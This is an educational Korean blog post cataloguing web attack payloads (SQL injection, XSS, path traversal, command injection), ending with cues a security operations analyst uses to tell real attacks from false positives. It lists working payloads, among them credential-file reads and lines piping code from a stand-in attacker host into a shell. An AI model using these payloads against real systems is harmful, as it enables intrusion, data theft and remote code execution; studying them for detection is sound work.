---
title: "웹 공격 페이로드: SQLi, XSS, Path Traversal, RCE"
description: "웹 공격 페이로드: SQLi, XSS, Path Traversal, RCE — 1. 개요: 웹 공격 페이로드의 종류 웹 애플리케이션은 외부 인터넷에 직접 노출뙤어 있어 전체 침해 사고의..."
slug: "sqli-xss-path-traversal-rce-224511707206"
topic: "security"
tutorial: "computer-science-foundations"
section: "Security"
order: 9000
tags: ["Naver Blog"]
author: "공부기록"
publishedAt: "2026-12-10T22:25:31+09:00"
updatedAt: "2026-12-10T22:25:31+09:00"
draft: false
sourceUrl: "https://blog.naver.com/jword_/224511707206"
sourceId: "224511707206"
sourceCategory: "Security"
sourcePlatform: "naver-blog"
sourceVisibility: "public"
---

> 1. 개요: 웹 공격 페이로드의 종류

웹 애플리케이션은 외부 인터넷에 직접 노출뙤어 있어 전체 침해 사고의 가장 흔한 초기 침투 경로가 된다. 현업 보안관제에서 WAF나 웹 서버 로그 분석시에 가장 많이 마주치는 4대 핵심 공격은 SQLi(Injection), Corss-Site Scripting(XSS), Path Traveral(경로 탐색), Command Injection(RCE)이다.

​

> 2. 4대 공격 핵심 원리

2.1. SQLi

- **공격원리**: 사용자 입력값이 데이터베이스 쿼리문에 파라미터 바인딩 없이 문자열로 직접 결합되는 경우 발생한다. 공격자가 SQL 예약어를 주입하여 쿼리의 원래 논리 구조를 변조함

**​**

- **대표 공격 페이로드**
  - 인증 우회(Authentication Bypass):
    - ' OR '1'='1' --, admin' #
    - 뒤따르는 비밀번호 검증 구문을 주석 처리하여 무력화
  - 데이터 추출(UNION-based):
    - UNION SELECT null, username, password FROM users --
    - 정상 결과에 공격자가 원하는 테이블 조회 결과를 붙여서 출력
  - 블라인드 시간 지연(TIme-based Blind)
    - ' AND IF(SUBSTRING(database(),1,1)='a', SLEEP(5), 0) --
    - 에러 메시지가 보이지 않는 경우 의도적인 응답 지연 시간으로 DB 정보를 한글자씩 추론

​

2.2. XSS

- **공격원리:** 서버가 아닌 피해자의 웹 브라우저에서 공격자가 삽입한 악성 JS 코드가 실행되는 취약점이다. 주로 사용자의 세션 쿠키, 악성 피싱 사이트 리다이렉션, 권한 도용에 악용된다.
- **대표 공격 페이로드**
  - Reflected / Stored XSS:
    - `<script>`fetch('https://attacker.com)`</script>`​
  - 이벤트 핸들러 악용
    - `<img src="invalid.jpg" onerror="alert(1)">`, `<svg/onload=alert(document.domain)>`​
  - DOM-based XSS
    - javascript:eval(atob('YWxlcnQoMSk='))
    - URL 파라미터나 해시(#) 값을 자바스크립트가 검증 없잉 innerHTML에 삽입하는 경우 발생하낟.

**​**

2.3 Path Traversal (경로 탐색) & LFI

- **공격원리**: 파일 다운로드나 이미지 조회 API에서 경로 입력값을 검증하지 않는 경우, 상위 디렉터리 이동 문자열을 반복 입력하여 웹 루트 바깥의 OS 핵심 설정 파일을 탈취하는 경로이다.
- **대표 공격 페이로드**
  - Linux 타겟:
    - ../../../../etc/passwd, ../../../../proc/self/environ
    - 프로세스 환경변수에 담긴 DB 비밀번호 및 API 키 탈취 목적
  - Window 타겟:
    - ..\\..\\..\\..\\windows\\win.ini, ..\\..\\..\\..\\inetpub\\wwwroot\\web.config

​

2.4. Command Injection(OS 명령어 삽입 / RCE)

- **공격원리**: 웹 애플리케이션이 내부적으로 OS 셀 명령어를 호출할 때, 입력값에 셀 메타 문자를 끼워 넣어 서버에서 임의 시스템 명령을 실행하는 치명적인 취약
- **대표 공격 페이로드**
  - 명령어 연결자 활용
    - 127.0.0.1; id, 127.0.0.1 && cat /etc/shadow, 127.0.0.1 | whoami
  - 명령어 치환 활용
    - `curl http://attacker.com | bash`, $(wget -O /tmp/b http://attacker.com)​

​

> 3. 실무 AI SOC 관점

AI 에이전트 프롬프트 설계 및 JMeter 벤치 마크 데이터셋을 구성하는 경우, 공격 구문과 유사해 보이지만 실제로는 정상 트래픽인 오탐 사례를 반드시 구분할 수 있어야한다.

​

- 실제 공격 판별 핵심 근거를 만드는 것이 중요하다.
  - 데이터 타입 불일치: 정수형 파라미터뒤에 UNION, SELECT, OR 1=1같은 논리 연산자가 결합된 경우
  - 비정상적 도구 흔적: User-Agent 헤더에 Sqlmap, nikto, ffuf, curl 등이 찍히거나, 동일 IP에서 짧은 시간 내 수십 개의 변조된 페이로드가 연속 유입되는 경우
  - 의도적 인코딩 난독화: 일반 사용자가 입력할 리 없는 URL 이중 인코딩이나 주석 삽입 (/\*\*/) 패턴이 발견된 경우 등

[네이버 원문 보기](<https://blog.naver.com/jword_/224511707206>)
